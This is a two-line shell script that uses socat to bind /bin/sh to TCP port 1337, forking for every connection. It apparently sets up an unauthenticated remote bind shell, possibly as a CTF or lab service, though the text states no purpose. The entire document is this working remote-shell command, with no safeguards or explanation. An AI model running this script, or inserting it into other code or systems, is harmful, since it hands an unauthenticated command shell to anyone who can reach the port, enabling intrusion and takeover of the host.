#!/bin/sh
socat TCP-LISTEN:1337,fork,reuseaddr EXEC:/bin/sh